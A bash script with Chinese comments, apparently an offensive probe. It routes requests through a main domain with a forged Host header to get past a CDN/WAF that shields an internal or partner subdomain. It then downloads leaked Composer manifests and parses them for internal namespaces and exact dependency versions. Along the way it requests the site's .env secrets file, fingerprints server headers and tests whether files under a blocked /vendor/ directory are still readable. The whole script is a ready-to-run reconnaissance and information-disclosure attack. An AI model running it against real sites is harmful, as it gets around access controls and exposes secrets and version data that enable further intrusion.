#!/usr/bin/env bash
# 场景：partner/内部子域被边缘(CDN/WAF)按 Host 过滤，直连源站或直连子域超时；
#       主 zone 的 SNI 仍可携带 Host 头到同一源站，从而读到 web 根遗留的 composer 三件套。
# 用法：MAIN=https://<主域> PARTNER=<目标子域> bash composer_trio_host_route_probe.sh
set -u
MAIN="${MAIN:?用法: MAIN=https://<主域> PARTNER=<子域> bash $0}"
PARTNER="${PARTNER:?缺 PARTNER 子域}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
C="curl -4 -sS -k --noproxy * -m 25 -A ${UA}"

echo "== [0] 对照（排除伪 200 / 兜底页）=="
$C -H "Host: ${PARTNER}" -o /dev/null \
   -w "  /zz-not-exist-$RANDOM -> %{http_code} %{size_download}\n" \
   "${MAIN}/zz-not-exist-$RANDOM"
$C -H "Host: ${PARTNER}" -o /dev/null -w "  /.env -> %{http_code} %{size_download}\n" "${MAIN}/.env"

echo "== [1] composer 三件套 =="
for f in composer.json composer.lock vendor/composer/installed.json; do
  out="$(echo "$f" | tr '/' '_')"
  $C -H "Host: ${PARTNER}" -o "$out" \
     -w "  /$f -> %{http_code} %{size_download} %{content_type}\n" "${MAIN}/$f"
done

echo "== [2] 内部命名空间 / 精确版本 / 交叉校验 =="
python3 - <<'PY'
import json, os
def load(p):
    try:
        return json.load(open(p))
    except Exception as e:
        print(f"  {p}: 不可解析/不存在 ({e})"); return None

j = load("composer.json")
if j:
    print("  psr-4      :", j.get("autoload", {}).get("psr-4"))
    print("  autoload.files:", j.get("autoload", {}).get("files"))
    print("  require    :", j.get("require"))
    print("  platform.php:", j.get("config", {}).get("platform", {}).get("php"))

l = load("composer.lock")
if l:
    pk = l.get("packages", [])
    for p in sorted(pk, key=lambda x: x.get("name", "")):
        print(f'  {p.get("name",""):40s} {p.get("version",""):14s} {p.get("time","")}')
    print(f"  total={len(pk)} content-hash={l.get('content-hash')}")

i = load("vendor_composer_installed.json")
if i:
    pk = i.get("packages", i if isinstance(i, list) else [])
    print(f"  installed total={len(pk)}")
    for p in pk[:5]:
        print("   *", p.get("name"), p.get("version"))
PY

echo "== [3] 中间件指纹（X-Mod-Pagespeed / Server）=="
$C -H "Host: ${PARTNER}" -D - -o /dev/null "${MAIN}/" | grep -iE '^(server|x-mod-pagespeed|x-powered-by|cache-control)' || true

echo "== [4] 单目录被禁但深层文件仍可读的旁证 =="
for p in /vendor/ /vendor/composer/ /vendor/autoload.php /index.php; do
  $C -H "Host: ${PARTNER}" -o /dev/null -w "  $p -> %{http_code} %{size_download}\n" "${MAIN}${p}"
done

# 判据汇总：
#   composer.json  200 + application/json + 含 autoload/require      => 命名空间与依赖约束泄露
#   composer.lock  200 + 含 packages[]/content-hash                  => 精确版本指纹成立
#   installed.json 200 + packages[] 每项有 name/version              => 与 lock 交叉校验
#   /vendor/       403 但 installed.json 200                          => deny 只盖目录索引，不影响结论
#   对照路径 200 且同尺寸                                              => 伪 200，结论作废